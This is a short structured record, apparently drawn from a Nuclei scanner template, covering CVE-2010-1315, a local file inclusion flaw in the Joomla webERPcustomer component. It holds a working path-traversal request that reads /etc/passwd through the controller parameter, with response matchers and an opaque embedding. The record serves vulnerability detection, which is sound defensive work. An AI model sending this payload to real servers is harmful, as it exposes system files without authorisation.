# Slot: d07af99b1ed1fea3
## Domain
security/nuclei/medium

## Invariant
Joomla! Component webERPcustomer - Local File Inclusion

## Context
tags: cve, cve2010, joomla, lfi, edb, packetstorm, joomlamo, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1315.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_weberpcustomer&controller=../../../../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
5un4Ahvs+QP7+wz5BwQOAfkN9/r/9goA9wP68wfHBewC/gL+/v3uFwEA9gH47wgLCP4H5PkB//0TDPn9/g7FGAgM9ev4CvESCCcRCP8C+fnyAgT6CBgBEAzx9e0hCdwDBfz7f+v1/PMVB//0BP0A+f/mBecC+f0OAgsRAgsDBgUSGP4RBAX79vYJEPv4A/f5ARPyEPXt/RL0GAAH+Qf7CAveCSzq1vMPDfz8FRLyAAv5KPgDBwryEf/u8ur0Bd77A/sS+/nvCukvFwMS4Pb27gL89v0HEd8I7RoaBfwF7JISAPrx7gcJ9P8UAvni9gwM7ukM+ffiDx34OAYN8Q0iCOUE8P4TERb/CAPjCv0CBAjo/w35GRrw/wv2AQ8G++4OBgj+Gfj3FgT6AAv/9QQKFe8N/vcE4fwW+wL09PwOAKkAEgn4/ffr7v39DPr7/xEMBxHw8wxHEucJ+PoBA/kAFwYTDgf9//HxEu/3+PL3+Qf9EQUEAAoNBen8+BAAAg/3

## Metadata
- source: marked
- severity: medium
